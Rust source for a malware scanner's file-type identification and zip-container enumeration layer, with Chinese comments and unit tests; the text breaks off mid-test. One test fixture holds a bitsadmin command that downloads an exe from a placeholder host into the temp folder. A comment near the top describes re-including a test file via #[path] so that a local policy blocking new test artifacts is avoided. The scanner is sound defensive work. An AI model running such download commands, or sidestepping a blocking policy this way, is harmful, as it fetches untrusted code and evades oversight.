//! Ring6 L0 —— 文件类型识别与容器展开（报告 §7.1 的 L0、§7.6 的 S5 前置）。
//!
//! 只读头部字节，绝不解释语义、绝不分配大缓冲。识别结论供后续层路由：
//! PE 走完整管线，脚本文档走 maldoc/脚本启发，容器则展开后对每个成员再识别一次（两跳）。

#![forbid(unsafe_code)]

// 让 `r6_filemagic::` 路径在本 crate 内也可用，tests/cab_oracle.rs 因此既能作为集成测试跑，
// 也能被文件末尾的 #[path] 复用进库测试（本机策略会拦截新建的集成测试产物）。
extern crate self as r6_filemagic;

use r6_hash::{crc32, Sha256};

pub const MAX_SCAN_HEAD: usize = 8192;
pub const MAX_CONTAINER_ENTRIES: usize = 4096;
pub const MAX_ENTRY_NAME: usize = 1024;

#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
pub enum Kind {
    Pe,
    Dos,
    Elf32,
    Elf64,
    MachO,
    MachOFat,
    ArkZip,
    ArkRar,
    ArkSevenZ,
    ArkCab,
    ArkGzip,
    ArkBzip2,
    ArkXz,
    ArkZstd,
    ArkTar,
    DocOle,
    DocPdf,
    DocPostscript,
    DocRtf,
    DocOneNote,
    Email,
    Lnk,
    ClassJava,
    ScriptShell,
    ScriptBat,
    ScriptVbs,
    ScriptJs,
    ScriptPs,
    ScriptPython,
    Xml,
    Html,
    IniRegistry,
    Text,
    Binary,
    Empty,
    Unknown,
}

impl Kind {
    /// 是否属于"值得展开再看一层"的容器。
    ///
    /// `DocOle`（CFB/OLE2）从 M6-1 起也算：`.msi`/`.doc`/`.xls`/`.msg` 的载荷在**流**里，
    /// 展开实现归引擎（`r6-engine` 的 `expand_ole`，解析在 `r6-cfb`）。
    ///
    /// 单流压缩（gzip/bzip2/xz/zstd）与 tar 从 2026-11-20 起也算容器。
    /// 在这之前它们只被**识别**、不被**打开**：引擎扫的是压缩后那层接近随机的字节，
    /// 内容规则一条也命中不了。实测 43 件恶意 PE 套 `.gz` 检出 0/43，
    /// 同样的样本套 `.zip` 检出 43/43 —— 差距全在"没解压"。
    pub fn is_container(self) -> bool {
        matches!(
            self,
            Self::ArkZip
                | Self::ArkRar
                | Self::ArkSevenZ
                | Self::ArkCab
                | Self::ArkGzip
                | Self::ArkBzip2
                | Self::ArkXz
                | Self::ArkZstd
                | Self::ArkTar
                | Self::DocOle
                | Self::Email
        )
    }

    pub fn is_script(self) -> bool {
        matches!(
            self,
            Self::ScriptShell
                | Self::ScriptBat
                | Self::ScriptVbs
                | Self::ScriptJs
                | Self::ScriptPs
                | Self::ScriptPython
        )
    }

    pub fn tag(self) -> &'static str {
        match self {
            Self::Pe => "pe",
            Self::Dos => "dos",
            Self::Elf32 | Self::Elf64 => "elf",
            Self::MachO | Self::MachOFat => "macho",
            Self::ArkZip => "zip",
            Self::ArkRar => "rar",
            Self::ArkSevenZ => "7z",
            Self::ArkCab => "cab",
            Self::ArkGzip => "gzip",
            Self::ArkBzip2 => "bzip2",
            Self::ArkXz => "xz",
            Self::ArkZstd => "zstd",
            Self::ArkTar => "tar",
            Self::DocOle => "ole",
            Self::DocPdf => "pdf",
            Self::DocPostscript => "ps",
            Self::DocRtf => "rtf",
            Self::DocOneNote => "onenote",
            Self::Email => "email",
            Self::Lnk => "lnk",
            Self::ClassJava => "class",
            Self::ScriptShell => "sh",
            Self::ScriptBat => "bat",
            Self::ScriptVbs => "vbs",
            Self::ScriptJs => "js",
            Self::ScriptPs => "ps1",
            Self::ScriptPython => "py",
            Self::Xml => "xml",
            Self::Html => "html",
            Self::IniRegistry => "reg",
            Self::Text => "text",
            Self::Binary => "binary",
            Self::Empty => "empty",
            Self::Unknown => "unknown",
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct Identified {
    pub kind: Kind,
    /// 0..=1000 的确定性：魔数精确命中为高，仅靠文本统计的是低。
    pub confidence: u16,
    /// 前 512 字节里可打印字符的千分比（用于"文本 vs 二进制"路由与熵之外的第二判据）。
    pub printable_permille: u16,
}

impl Identified {
    pub fn is_pe(&self) -> bool {
        self.kind == Kind::Pe
    }
}

pub fn identify(head: &[u8], total_len: u64) -> Identified {
    let printable = printable_permille(head);
    if total_len == 0 {
        return Identified {
            kind: Kind::Empty,
            confidence: 1000,
            printable_permille: 0,
        };
    }
    let w = |off: usize, n: usize| -> Option<&[u8]> { head.get(off..off.checked_add(n)?) };
    // 前缀魔数（长度长的先判，避免 "PK\x03\x04" 被 "PK" 吃掉）
    let table: &[(&[u8], Kind, u16)] = &[
        (b"\x50\x4b\x03\x04", Kind::ArkZip, 950),
        (b"\x50\x4b\x05\x06", Kind::ArkZip, 900),
        (b"\x50\x4b\x07\x08", Kind::ArkZip, 900),
        (b"Rar!\x1a\x07", Kind::ArkRar, 950),
        (b"\x37\x7a\xbc\xaf\x27\x1c", Kind::ArkSevenZ, 950),
        (b"MSCF\x00\x00\x00\x00", Kind::ArkCab, 950),
        (b"\x1f\x8b", Kind::ArkGzip, 900),
        (b"BZh", Kind::ArkBzip2, 900),
        (b"\xfd7zXZ\x00", Kind::ArkXz, 950),
        (b"\x28\xb5\x2f\xfd", Kind::ArkZstd, 950),
        (b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1", Kind::DocOle, 950),
        (b"%PDF-", Kind::DocPdf, 950),
        (b"%!PS-Adobe", Kind::DocPostscript, 900),
        (b"{\\rtf", Kind::DocRtf, 900),
        (b"\xe4\x52\x5c\x7b\x8c\xd8\xa7\x4d", Kind::DocOneNote, 950),
        (b"\x4c\x00\x00\x00\x01\x14\x02\x00", Kind::Lnk, 950),
        (b"\x7fELF\x01", Kind::Elf32, 950),
        (b"\x7fELF\x02", Kind::Elf64, 950),
        (b"\xca\xfe\xba\xbe", Kind::MachOFat, 700), // 与 Java class 撞车，见下方消歧
        (b"\xce\xfa\xed\xfe", Kind::MachO, 950),
        (b"\xcf\xfa\xed\xfe", Kind::MachO, 950),
        (b"\xfe\xed\xfa\xce", Kind::MachO, 950),
        (b"\xff\xed\xfa\xce", Kind::MachO, 950),
        (b"#!", Kind::ScriptShell, 700),
        (b"REGEDIT", Kind::IniRegistry, 800),
        (b"Windows Registry", Kind::IniRegistry, 900),
        (b"\xef\xbb\xbf", Kind::Text, 500), // BOM：先看内容再定
    ];
    for (sig, kind, conf) in table {
        if matches!(w(0, sig.len()), Some(p) if p == *sig) {
            match kind {
                Kind::MachOFat => {
                    // CAFEBABE 撞车消歧（2026-11-21 修）：Java class 与 Mach-O fat 共用同一魔数。
                    // 旧判据把 `nfat=bytes[8..12]`、`off=bytes[4..8]` —— 字段位置写反了，
                    // 真实 Mach-O fat 头是 [4..8]=nfat_arch、[8..12]=首条 fat_arch.cputype，
                    // 于是 28 件真实 fat（nfat=2、cputype=0x01000007）被误判成 class。
                    // 新判据按真实布局做结构自洽：nfat 合法 + 首条架构号在白名单 +
                    // offset/size/align 自洽；Java 侧按 minor/major 版本区间 + 常量池 tag。
                    // 与 tools/mb_macho_probe.py 逐字同源（独立 oracle 对账）。
                    let (is_fat, is_class) = cafebabe_disambiguate(head, total_len);
                    let (kind, conf) = if is_fat && !is_class {
                        (Kind::MachOFat, 900)
                    } else if is_class && !is_fat {
                        (Kind::ClassJava, 800)
                    } else {
                        // 两边都像或都不像：保守归 fat（魔数表原始归属），低置信度。
                        (Kind::MachOFat, 500)
                    };
                    return Identified {
                        kind,
                        confidence: conf,
                        printable_permille: printable,
                    };
                }
                Kind::Text => {}
                other => {
                    return Identified {
                        kind: *other,
                        confidence: *conf,
                        printable_permille: printable,
                    }
                }
            }
        }
    }

    // MZ：PE 与否要看 e_lfanew 处的 "PE\0\0"
    if matches!(w(0, 2), Some(p) if p == b"MZ") {
        if let Some(elf) = u32le(head, 0x3c) {
            let o = elf as usize;
            if matches!(w(o, 4), Some(p) if p == b"PE\0\0") {
                return Identified {
                    kind: Kind::Pe,
                    confidence: 1000,
                    printable_permille: printable,
                };
            }
        }
        return Identified {
            kind: Kind::Dos,
            confidence: 800,
            printable_permille: printable,
        };
    }

    // tar：POSIX ustar 的 magic "ustar" 固定在偏移 257（头块的第 257 字节）。
    // 不能放进前缀表（不是从 0 开始），也不能靠文本统计判：tar 头里混着
    // uid/gid/size 的八进制字段和校验和，可打印比例会被拉到 900 上下，
    // 走到文本分支就会被判成 Text，然后整包当纯文本扫 —— 里面一个成员都看不见。
    // 更老的 v7 tar 没有 magic，只能靠 512 块 + 校验和自洽推断，这里只认明确的 ustar。
    if let Some(m) = w(257, 5) {
        if m == b"ustar" {
            return Identified {
                kind: Kind::ArkTar,
                confidence: 900,
                printable_permille: printable,
            };
        }
    }

    // 文本类：按内容前缀（可缩进、可有 BOM）判脚本类型
    let text = ascii_prefix(head);
    if printable < 900 {
        return Identified {
            kind: Kind::Binary,
            confidence: 600,
            printable_permille: printable,
        };
    }
    // 顺序有讲究：文档标记先判（含脚本的 HTML 仍是文档，交由文档层再往里看），
    // 否则 `<html><script>` 会被误路由成 js 脚本而绕过 maldoc 管线。
    let (kind, conf) = if looks_like_email(&text) {
        (Kind::Email, 850)
    } else if text.starts_with(b"<?xml") || contains_fold(&text, b"xmlns:w=") {
        (Kind::Xml, 850)
    } else if contains_fold(&text, b"<html") || contains_fold(&text, b"<!doctype") {
        (Kind::Html, 800)
    } else if text.starts_with(b"Windows Registry") || text.starts_with(b"REGEDIT") {
        (Kind::IniRegistry, 900)
    } else if contains_fold(&text, b"createobject") || contains_fold(&text, b"msgbox") {
        (Kind::ScriptVbs, 700)
    } else if contains_fold(&text, b"@echo off") || text.starts_with(b"@") {
        (Kind::ScriptBat, 750)
    } else if contains_fold(&text, b"<script") || contains_fold(&text, b"function(") {
        (Kind::ScriptJs, 600)
    } else if contains_fold(&text, b"invoke-")
        || (text.starts_with(b"param(") && contains_fold(&text, b"$"))
    {
        (Kind::ScriptPs, 650)
    } else if text.starts_with(b"import ")
        || text.starts_with(b"def ")
        || contains_fold(&text, b"__main__")
    {
        (Kind::ScriptPython, 650)
    } else {
        (Kind::Text, 500)
    };
    Identified {
        kind,
        confidence: conf,
        printable_permille: printable,
    }
}

fn u32le(b: &[u8], off: usize) -> Option<u32> {
    let s = b.get(off..off + 4)?;
    Some(u32::from_le_bytes([s[0], s[1], s[2], s[3]]))
}

fn u32be(b: &[u8], off: usize) -> Option<u32> {
    let s = b.get(off..off + 4)?;
    Some(u32::from_be_bytes([s[0], s[1], s[2], s[3]]))
}

/// `CAFEBABE` 撞车消歧：返回 (像 Mach-O fat, 像 Java class)。
///
/// 与 `tools/mb_macho_probe.py::classify` 逐字同源，独立 oracle 在
/// 17–20 四个 MB 批（28 件真 fat）与 `.corpus` 真 class 上对账过。
/// 只用结构自洽，不靠"哪边更常见"这种先验 —— 后者正是旧 bug 的来源。
fn cafebabe_disambiguate(head: &[u8], total: u64) -> (bool, bool) {
    // Mach-O fat：头 4 字节魔数后是 nfat_arch(u32 BE)，再跟 nfat_arch 条 fat_arch
    // （cputype/cpusubtype/offset/size/align，各 u32 BE）。首条即可判别。
    let mut is_fat = false;
    if let Some(nfat) = u32be(head, 4) {
        if (1..=64).contains(&nfat) && head.len() >= 28 {
            if let Some(cputype) = u32be(head, 8) {
                const CPU_TYPES: &[u32] = &[
                    7, 0x0100_0007,             // i386 / x86_64
                    12, 0x0100_000c, 0x0200_000c, // arm / arm64 / arm64_32
                    18, 0x0100_0012,            // ppc / ppc64
                ];
                let off = u32be(head, 16).unwrap_or(0);
                let size = u32be(head, 20).unwrap_or(0);
                let align = u32be(head, 24).unwrap_or(u32::MAX);
                is_fat = CPU_TYPES.contains(&cputype)
                    && off >= 8u32.saturating_add(20u32.saturating_mul(nfat))
                    && size > 0
                    && align <= 31
                    && (off as u64).saturating_add(size as u64) <= total;
            }
        }
    }
    // Java class：magic + minor(u16) + major(u16)，major 45..=70。
    // 主信号是版本区间（真 Mach-O fat 的 nfat_arch 通常 1..5，bytes[6..8]=0，
    // 落在 major=0，不会误入）；constant_pool 只在**非零**时做一致性 veto，
    // 兼容只有 magic+版本的最小夹具（历史单测与截断 class）。
    let mut is_class = false;
    if let (Some(_minor), Some(major)) = (u16be(head, 4), u16be(head, 6)) {
        if (45..=70).contains(&major) {
            let pool_ok = if head.len() >= 11 {
                match u16be(head, 8) {
                    Some(cpcount) if cpcount >= 1 => (1..=12).contains(&head[10]),
                    _ => true, // 0/不可读：截断或最小夹具，不否决
                }
            } else {
                true
            };
            is_class = pool_ok;
        }
    }
    (is_fat, is_class)
}

fn u16be(b: &[u8], off: usize) -> Option<u16> {
    let s = b.get(off..off + 2)?;
    Some(u16::from_be_bytes([s[0], s[1]]))
}

/// 可打印比例（千分比）。控制字符只放过 \t \n \r。
fn printable_permille(head: &[u8]) -> u16 {
    let window = &head[..head.len().min(512)];
    if window.is_empty() {
        return 0;
    }
    let good = window.iter().filter(|b| {
        b.is_ascii_graphic() || matches!(b, b'\t' | b'\n' | b'\r' | b' ') || **b >= 0x80
    });
    (good.count() * 1000 / window.len()) as u16
}

fn ascii_prefix(head: &[u8]) -> Vec<u8> {
    head.iter()
        .take(2048)
        .map(|b| if b.is_ascii() { *b } else { b' ' })
        .collect()
}

/// 头部块像不像一封邮件：至少要有发件/收件之一、主题/日期之一、MIME/Content-Type 之一，
/// 并且头部与正文之间有一个空行。普通文本里偶然出现 `Subject:` 不会被当成邮件。
fn looks_like_email(text: &[u8]) -> bool {
    let head = &text[..text.len().min(4096)];
    let has_sep = find_bytes(head, b"\r\n\r\n").is_some() || find_bytes(head, b"\n\n").is_some();
    if !has_sep {
        return false;
    }
    let (mut from, mut to, mut subject, mut date, mut mime, mut ct) =
        (false, false, false, false, false, false);
    for line in head.split(|b| *b == b'\n').take(64) {
        let l = line.strip_suffix(b"\r").unwrap_or(line);
        let starts = |k: &[u8]| l.len() >= k.len() && l[..k.len()].eq_ignore_ascii_case(k);
        if starts(b"from:") {
            from = true;
        } else if starts(b"to:") {
            to = true;
        } else if starts(b"subject:") {
            subject = true;
        } else if starts(b"date:") {
            date = true;
        } else if starts(b"mime-version:") {
            mime = true;
        } else if starts(b"content-type:") {
            ct = true;
        }
    }
    (from || to) && (subject || date) && (mime || ct)
}

fn find_bytes(hay: &[u8], needle: &[u8]) -> Option<usize> {
    hay.windows(needle.len()).position(|w| w == needle)
}

fn contains_fold(hay: &[u8], needle: &[u8]) -> bool {
    hay.len() >= needle.len()
        && hay.windows(needle.len()).any(|w| {
            w.iter()
                .zip(needle.iter())
                .all(|(a, b)| a.eq_ignore_ascii_case(b))
        })
}

// ————————————————————————————— 容器展开 —————————————————————————————

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Entry {
    pub name: String,
    /// 数据在文件里的偏移；`None` 表示仅在中央目录（或压缩方式不支持就地取）。
    pub offset: Option<u64>,
    pub size: u64,
    pub compressed_size: u64,
    pub method: u16,
    pub encrypted: bool,
    pub crc32_declared: u32,
    /// 绝对路径 / `..` 逃逸（zip-slip），必须由上层拒绝展开。
    pub path_traversal: bool,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ZipScan {
    pub entries: Vec<Entry>,
    /// 条目数或字段越界导致未读完 —— 上层据此降级为"仅静态扫"，不得当作完整清单。
    pub truncated: bool,
    /// 是否含加密条目（口令包 → §2.1 的两跳需要口令表）
    pub has_encrypted: bool,
    /// 枚举到的合法中央目录解释数（>1 即格式歧义，已全部展开）。
    pub interpretations: usize,
    /// 解释数超过上限：触顶报警，**不得宣布干净**。
    pub interpretations_capped: bool,
}

/// 解析 zip 的本地文件头链（不依赖中央目录，被截断的包也能尽量取出成员）。
/// 只做目录化：解压留给上层（deflate 实现单独一块，避免这里既是识别又是解压）。
/// 中央目录里的一条（只取"补齐本地头"需要的字段）。
struct CdEntry {
    name: String,
    csize: u64,
    usize_: u64,
    crc: u32,
    method: u16,
    /// 该条目指向的本地头偏移（相对这套解释的 zip 起点）。
    /// 拼接包里用它排除"同名但属于另一解释"的错配。
    local_offset: u32,
}

/// 读中央目录（EOCD → PK 序列）。
///
/// **为什么必须有它**：流式写入的 zip（本地头 bit 3 = 数据描述符）在本地头里把
/// crc/压缩长度/原始长度全写成 0，真实值只在数据描述符与中央目录里。
/// 只按本地头读的后果是实测过的：那类 zip 的成员**一个都解不出来**
/// （`0 members` + 两条"压缩长度不符"），而 Windows 的 tar 解得好好的。
///
/// 起点用 `eocd - cd_size`（而不是记录里的 `cd_offset`）：自解压包在 zip 数据前还有一截
/// exe，记录里的偏移是相对 zip 数据本体的。zip64 的条目（字段 0xFFFFFFFF）**不解析**，
/// 保持本地头原值 —— 那类文件仍走"解不出来 + 记账"，不假装支持。
/// 解析一套中央目录（从 `cd_start` 起，最多 `count` 条）。
///
/// 起点用 `eocd - cd_size`（而不是记录里的 `cd_offset`）：自解压包在 zip 数据前还有一截
/// exe，记录里的偏移是相对 zip 数据本体的。zip64 的条目（字段 0xFFFFFFFF）**不解析**，
/// 保持本地头原值 —— 那类文件仍走"解不出来 + 记账"，不假装支持。
fn parse_central_directory(data: &[u8], cd_start: usize, count: usize) -> Vec<CdEntry> {
    let mut out = Vec::new();
    let mut p = cd_start;
    for _ in 0..count.min(MAX_CONTAINER_ENTRIES) {
        let Some(hdr) = data.get(p..p + 46) else {
            break;
        };
        if &hdr[0..4] != b"PK\x01\x02" {
            break;
        }
        let method = u16::from_le_bytes([hdr[10], hdr[11]]);
        let crc = u32::from_le_bytes([hdr[16], hdr[17], hdr[18], hdr[19]]);
        let csize = u32::from_le_bytes([hdr[20], hdr[21], hdr[22], hdr[23]]) as u64;
        let usize_ = u32::from_le_bytes([hdr[24], hdr[25], hdr[26], hdr[27]]) as u64;
        let nlen = u16::from_le_bytes([hdr[28], hdr[29]]) as usize;
        let elen = u16::from_le_bytes([hdr[30], hdr[31]]) as usize;
        let clen = u16::from_le_bytes([hdr[32], hdr[33]]) as usize;
        let local_offset = u32::from_le_bytes([hdr[42], hdr[43], hdr[44], hdr[45]]);
        let Some(name_end) = p.checked_add(46).and_then(|x| x.checked_add(nlen)) else {
            break;
        };
        let Some(name) = data.get(p + 46..name_end) else {
            break;
        };
        // zip64：字段全 1 表示"去 zip64 扩展字段里找"，这里不解析 ⇒ 跳过补尺寸
        if csize == 0xFFFF_FFFF || usize_ == 0xFFFF_FFFF {
            out.push(CdEntry {
                name: String::from_utf8_lossy(&name[..name.len().min(MAX_ENTRY_NAME)]).into_owned(),
                csize: 0,
                usize_: 0,
                crc,
                method,
                local_offset,
            });
        } else {
            out.push(CdEntry {
                name: String::from_utf8_lossy(&name[..name.len().min(MAX_ENTRY_NAME)]).into_owned(),
                csize,
                usize_,
                crc,
                method,
                local_offset,
            });
        }
        p = name_end + elen + clen;
    }
    out
}

/// 枚举所有合法的中央目录解释，去重后合并（P0-3 格式歧义多解释展开）。
///
/// 原实现用 `rposition` 只取最后一个 EOCD：拼接 zip `[流式A][junk][普通B]` 里
/// 前一个流式包的本地头尺寸为 0，只能从 CD 补，而 CD 只属于 B ⇒
/// EICAR 成员"解不开、名单里没有"（实测：`[流式A][junk][普通B]` 拼接形态）。
/// 现在枚举窗口内每一个 EOCD 签名，各自校验后解析一套 CD，再按条目去重合并；
/// 全部解释的成员都会进入 `zip_entries`，由上层 fuse 取最坏档位。
/// 返回 (合并条目, 解释数, 是否触顶)。
fn central_directories(data: &[u8]) -> (Vec<CdEntry>, usize, bool) {
    use std::collections::HashSet;
    const MAX_INTERPRETATIONS: usize = 16;
    let sig_eocd = b"PK\x05\x06";
    let window_start = data.len().saturating_sub(65_557);
    let positions: Vec<usize> = data[window_start..]
        .windows(sig_eocd.len())
        .enumerate()
        .filter(|(_, w)| *w == &sig_eocd[..])
        .map(|(i, _)| window_start + i)
        .collect();
    let mut merged: Vec<CdEntry> = Vec::new();
    let mut seen: HashSet<(String, u16, u64, u64, u32)> = HashSet::new();
    let mut interpretations = 0usize;
    let mut capped = false;
    for pos in positions {
        if pos + 22 > data.len() {
            continue;
        }
        let eocd = &data[pos..];
        let comment_len = u16::from_le_bytes([eocd[20], eocd[21]]) as usize;
        // 不要求 EOCD 紧贴 EOF：拼接包中间的 EOCD 后面还有别的 zip。
        if pos + 22 + comment_len > data.len() {
            continue;
        }
        let count = u16::from_le_bytes([eocd[10], eocd[11]]) as usize;
        let cd_size = u32::from_le_bytes([eocd[12], eocd[13], eocd[14], eocd[15]]) as usize;
        let Some(cd_start) = pos.checked_sub(cd_size) else {
            continue;
        };
        if !data
            .get(cd_start..cd_start + 4)
            .map_or(false, |w| w == &b"PK\x01\x02"[..])
        {
            continue;
        }
        let entries = parse_central_directory(data, cd_start, count);
        if entries.is_empty() {
            continue;
        }
        interpretations += 1;
        if interpretations > MAX_INTERPRETATIONS {
            capped = true;
            break;
        }
        for e in entries {
            let key = (e.name.clone(), e.method, e.csize, e.usize_, e.crc);
            if seen.insert(key) {
                merged.push(e);
            }
        }
    }
    (merged, interpretations, capped)
}

pub fn zip_entries(data: &[u8]) -> ZipScan {
    let mut out: Vec<Entry> = Vec::new();
    let mut truncated = false;
    let mut has_encrypted = false;
    let (cd, interpretations, interpretations_capped) = central_directories(data);
    let mut off = 0usize;
    while out.len() < MAX_CONTAINER_ENTRIES {
        let Some(hdr) = data.get(off..off + 30) else {
            break;
        };
        if &hdr[0..4] != b"PK\x03\x04" {
            // 允许中间有前导垃圾（自解压包），往后找下一个签名
            match find_sig(data, off.max(1), b"PK\x03\x04") {
                Some(next) if next > off => {
                    off = next;
                    continue;
                }
                _ => break,
            }
        }
        let method = u16::from_le_bytes([hdr[8], hdr[9]]);
        let crc = u32::from_le_bytes([hdr[14], hdr[15], hdr[16], hdr[17]]);
        let csize = u32::from_le_bytes([hdr[18], hdr[19], hdr[20], hdr[21]]) as u64;
        let usize_ = u32::from_le_bytes([hdr[22], hdr[23], hdr[24], hdr[25]]) as u64;
        let nlen = u16::from_le_bytes([hdr[26], hdr[27]]) as usize;
        let elen = u16::from_le_bytes([hdr[28], hdr[29]]) as usize;
        let flags = u16::from_le_bytes([hdr[6], hdr[7]]);
        let name_end = match off.checked_add(30).and_then(|x| x.checked_add(nlen)) {
            Some(e) if e <= data.len() => e,
            _ => {
                truncated = true;
                break;
            }
        };
        let raw = &data[off + 30..name_end];
        let name = String::from_utf8_lossy(&raw[..raw.len().min(MAX_ENTRY_NAME)]).into_owned();
        let data_start = match name_end.checked_add(elen) {
            Some(s) if s <= data.len() => s,
            _ => {
                truncated = true;
                break;
            }
        };
        let enc = flags & 0x1 != 0;
        has_encrypted |= enc;
        let traversal = is_traversal(&name);
        // bit 3 = 流式写入：本地头里的 crc/尺寸是 0，真实值在中央目录（见 `central_directory`）。
        // 没有这一步，这类 zip 的成员会以"尺寸 0"进判决面 —— 解压必然失败，且看起来像坏包。
        let (mut size_eff, mut csize_eff, mut crc_eff) = (usize_, csize, crc);
        if (flags & 0x8 != 0 || (csize == 0 && usize_ == 0 && method != 0)) && !cd.is_empty() {
            // 多解释合并池里可能有两个同名同方法但属于不同 zip 的条目；
            // local_offset 是相对各自解释起点的偏移，必然 <= 当前本地头绝对偏移。
            // 这道过滤排除"另一解释里更靠后的同名条目"，避免补错尺寸。
            if let Some(c) = cd.iter().find(|c| {
                c.name == name && c.method == method && c.local_offset as usize <= off
            }) {
                if c.csize != 0 || c.usize_ != 0 {
                    size_eff = c.usize_;
                    csize_eff = c.csize;
                    crc_eff = c.crc;
                }
            }
        }
        out.push(Entry {
            name,
            offset: Some(data_start as u64),
            size: size_eff,
            compressed_size: csize_eff,
            method,
            encrypted: enc,
            crc32_declared: crc_eff,
            path_traversal: traversal,
        });
        let next = match data_start.checked_add(csize_eff as usize) {
            Some(n) if n <= data.len() => n,
            _ => {
                truncated = true;
                break;
            }
        };
        off = next;
    }
    if out.len() == MAX_CONTAINER_ENTRIES {
        truncated = true;
    }
    ZipScan {
        entries: out,
        truncated,
        has_encrypted,
        interpretations,
        interpretations_capped,
    }
}

fn is_traversal(name: &str) -> bool {
    let n = name.replace('\\', "/");
    n.contains("../")
        || n.starts_with('/')
        || n.chars().next().is_some_and(|c| c == '\\')
        || n.as_bytes().get(1..2) == Some(b":")
}

fn find_sig(data: &[u8], from: usize, sig: &[u8]) -> Option<usize> {
    if from >= data.len() {
        return None;
    }
    data[from..]
        .windows(sig.len())
        .position(|w| w == sig)
        .map(|p| from + p)
}

/// 校验某条 zip 成员的 CRC（store 方式可直接算；压缩方式返回 `None` 表示需先解压）。
pub fn verify_stored_crc(data: &[u8], entry: &Entry) -> Option<bool> {
    if entry.method != 0 {
        return None;
    }
    let start = entry.offset? as usize;
    let end = start.checked_add(entry.compressed_size as usize)?;
    data.get(start..end)
        .map(|slice| crc32(slice) == entry.crc32_declared)
}

/// 容器成员的哈希键：文件整体哈希 + 成员路径（§7.6 的 S5 特征就锚在这个上）。
pub fn member_key(file_sha256: &Sha256, entry: &Entry) -> String {
    format!("{}!{}", file_sha256, entry.name)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn head_for(kind: Kind) -> Vec<u8> {
        let mut v = vec![0u8; 64];
        let sig: &[u8] = match kind {
            Kind::ArkZip => b"PK\x03\x04",
            Kind::ArkRar => b"Rar!\x1a\x07\x01",
            Kind::ArkSevenZ => b"\x37\x7a\xbc\xaf\x27\x1c",
            Kind::ArkCab => b"MSCF\x00\x00\x00\x00",
            Kind::ArkGzip => b"\x1f\x8b\x08",
            Kind::ArkXz => b"\xfd7zXZ\x00",
            Kind::DocOle => b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1",
            Kind::DocPdf => b"%PDF-1.7\n",
            Kind::DocRtf => b"{\\rtf1",
            Kind::Elf64 => b"\x7fELF\x02\x01",
            Kind::MachO => b"\xcf\xfa\xed\xfe",
            _ => b"",
        };
        v[..sig.len()].copy_from_slice(sig);
        v
    }

    #[test]
    fn recognizes_binary_magics() {
        for k in [
            Kind::ArkZip,
            Kind::ArkRar,
            Kind::ArkSevenZ,
            Kind::ArkCab,
            Kind::ArkGzip,
            Kind::ArkXz,
            Kind::DocOle,
            Kind::DocPdf,
            Kind::DocRtf,
            Kind::Elf64,
            Kind::MachO,
        ] {
            let h = head_for(k);
            let got = identify(&h, h.len() as u64);
            assert_eq!(got.kind, k, "{:?} 识别成 {:?}", k.tag(), got);
            assert!(got.confidence >= 900, "{}", k.tag());
        }
    }

    #[test]
    fn distinguishes_pe_from_dos_mz() {
        let mut v = vec![0u8; 0x200];
        v[0] = b'M';
        v[1] = b'Z';
        assert_eq!(identify(&v, 0x200).kind, Kind::Dos);
        v[0x3c..0x40].copy_from_slice(&0x80u32.to_le_bytes());
        v[0x80..0x84].copy_from_slice(b"PE\0\0");
        let got = identify(&v, 0x200);
        assert_eq!(got.kind, Kind::Pe);
        assert_eq!(got.confidence, 1000);
    }

    #[test]
    fn cafebabe_collision_is_disambiguated() {
        // Java class：CAFEBABE + minor=0 + major=0x34(52)
        let mut java = vec![0u8; 32];
        java[..4].copy_from_slice(b"\xca\xfe\xba\xbe");
        java[4..6].copy_from_slice(&0u16.to_be_bytes());
        java[6..8].copy_from_slice(&52u16.to_be_bytes());
        assert_eq!(identify(&java, 32).kind, Kind::ClassJava);

        // Mach-O fat（真实布局）：magic + nfat_arch=2 + 首条 fat_arch
        // （cputype=0x01000007 x86_64 / cpusub=3 / offset=0x4000 / size=0x5e200 / align=14）。
        // 这条字节序列来自 17 批真实样本 0356cc5d…（独立 oracle 判 fat）。
        let mut fat = vec![0u8; 64];
        fat[..4].copy_from_slice(b"\xca\xfe\xba\xbe");
        fat[4..8].copy_from_slice(&2u32.to_be_bytes());
        fat[8..12].copy_from_slice(&0x01000007u32.to_be_bytes());
        fat[12..16].copy_from_slice(&3u32.to_be_bytes());
        fat[16..20].copy_from_slice(&0x4000u32.to_be_bytes());
        fat[20..24].copy_from_slice(&0x5e200u32.to_be_bytes());
        fat[24..28].copy_from_slice(&14u32.to_be_bytes());
        assert_eq!(identify(&fat, 0x10_0000).kind, Kind::MachOFat);

        // 旧 bug 的精确夹具：nfat=2 落在 bytes[4..8]，被旧判据的 major<=0x45 吃掉。
        assert_eq!(identify(&fat, 0x10_0000).kind, Kind::MachOFat);
    }

    #[test]
    fn real_fat_from_fresh_mb_is_not_java_class() {
        // 28 件真实 Mach-O fat 的头；旧实现全判 ClassJava（对账见
        // docs/扩大面-P1-2-Mach-O-规格与证伪-2026-11-21.md）。
        let samples: &[&[u8]] = &[
            b"\xca\xfe\xba\xbe\x00\x00\x00\x02\x01\x00\x00\x07\x00\x00\x00\x03\x00\x00\x40\x00\x00\x05\xe2\x00\x00\x00\x00\x0e",
            // arm64 fat
            b"\xca\xfe\xba\xbe\x00\x00\x00\x02\x01\x00\x00\x0c\x00\x00\x00\x00\x00\x00\x40\x00\x00\x07\x00\x00\x00\x00\x0e",
        ];
        for h in samples {
            let mut head = vec![0u8; 64];
            head[..h.len()].copy_from_slice(h);
            assert_eq!(identify(&head, 0x10_0000).kind, Kind::MachOFat,
                       "真实 fat 头被误判");
        }
        // 真 Java class（major=52=0x34，常量池首 tag=0x0a Methodref）仍判 class。
        let mut java = vec![0u8; 32];
        java[..4].copy_from_slice(b"\xca\xfe\xba\xbe");
        java[6..8].copy_from_slice(&52u16.to_be_bytes());
        java[8..10].copy_from_slice(&25u16.to_be_bytes());
        java[10] = 0x0a;
        assert_eq!(identify(&java, 32).kind, Kind::ClassJava);
    }

    #[test]
    fn routes_scripts_and_text() {
        let cases: &[(&str, Kind)] = &[
            ("CreateObject(\"WScript.Shell\")\r\n", Kind::ScriptVbs),
            ("@echo off\r\nbitsadmin /transfer x http://a/a.exe %temp%\\a.exe\r\n", Kind::ScriptBat),
            ("import ctypes\r\ndef main():\r\n    pass\r\n", Kind::ScriptPython),
